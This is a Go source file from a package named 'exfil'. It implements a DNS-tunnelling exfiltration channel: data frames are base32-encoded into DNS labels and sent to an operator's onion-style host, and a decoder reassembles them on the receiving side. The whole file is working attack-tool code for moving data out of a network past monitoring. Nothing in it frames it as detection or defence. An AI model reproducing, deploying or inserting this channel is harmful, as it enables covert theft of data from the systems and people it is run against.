package exfil

import (
	"context"
	"encoding/base32"
	"errors"
	"strings"
)

type DNSPacket struct {
	DestinationHost string
	JobID           string
	ChunkIndex      int
	Labels          []string
	FrameBytes      int
}

type DNSResponse struct {
	Accepted bool
}

type DNSSender interface {
	SendDNS(ctx context.Context, req DNSPacket) (DNSResponse, error)
}

type DNSTransport struct {
	Guard  EgressGuard
	Sender DNSSender
}

func NewDNSTransport(guard EgressGuard, sender DNSSender) (*DNSTransport, error) {
	if guard == nil || sender == nil {
		return nil, errors.New("exfil: DNS transport requires guard and sender")
	}
	return &DNSTransport{Guard: guard, Sender: sender}, nil
}

func (t *DNSTransport) Send(ctx context.Context, dest OperatorDestination, jobID string, chunkIndex int, frame []byte) error {
	if t == nil || t.Guard == nil || t.Sender == nil {
		return errors.New("exfil: DNS transport is not configured")
	}
	if err := checkEgressGuard(ctx, t.Guard); err != nil {
		return err
	}
	if dest.Channel != ChannelDNS {
		return ErrDestinationUnknown
	}
	host, ok := extractDNSOnionHost(dest.Endpoint)
	if !ok {
		return ErrDestinationUnknown
	}
	if len(frame) == 0 || len(frame) > maxTransferFrameBytes {
		return ErrExfilSize
	}
	labels, err := encodeDNSLabels(frame)
	if err != nil {
		return err
	}
	if len(labels) > stageMaxDNSLabels {
		return ErrExfilSize
	}
	resp, err := t.Sender.SendDNS(ctx, DNSPacket{
		DestinationHost: host, JobID: jobID, ChunkIndex: chunkIndex,
		Labels: labels, FrameBytes: len(frame),
	})
	if err != nil {
		return err
	}
	if !resp.Accepted {
		return ErrTransportStatus
	}
	return nil
}

// DecodeDNSLabels reverses the base32 label encoding for tests/ingest.
func DecodeDNSLabels(labels []string) ([]byte, error) {
	if len(labels) == 0 || len(labels) > stageMaxDNSLabels {
		return nil, ErrExfilTamper
	}
	enc := base32.StdEncoding.WithPadding(base32.NoPadding)
	var out []byte
	for _, label := range labels {
		if label == "" || len(label) > 63 || label != strings.ToLower(label) {
			return nil, ErrExfilTamper
		}
		part, err := enc.DecodeString(strings.ToUpper(label))
		if err != nil {
			return nil, ErrExfilTamper
		}
		out = append(out, part...)
		if len(out) > maxTransferFrameBytes {
			return nil, ErrExfilSize
		}
	}
	return out, nil
}
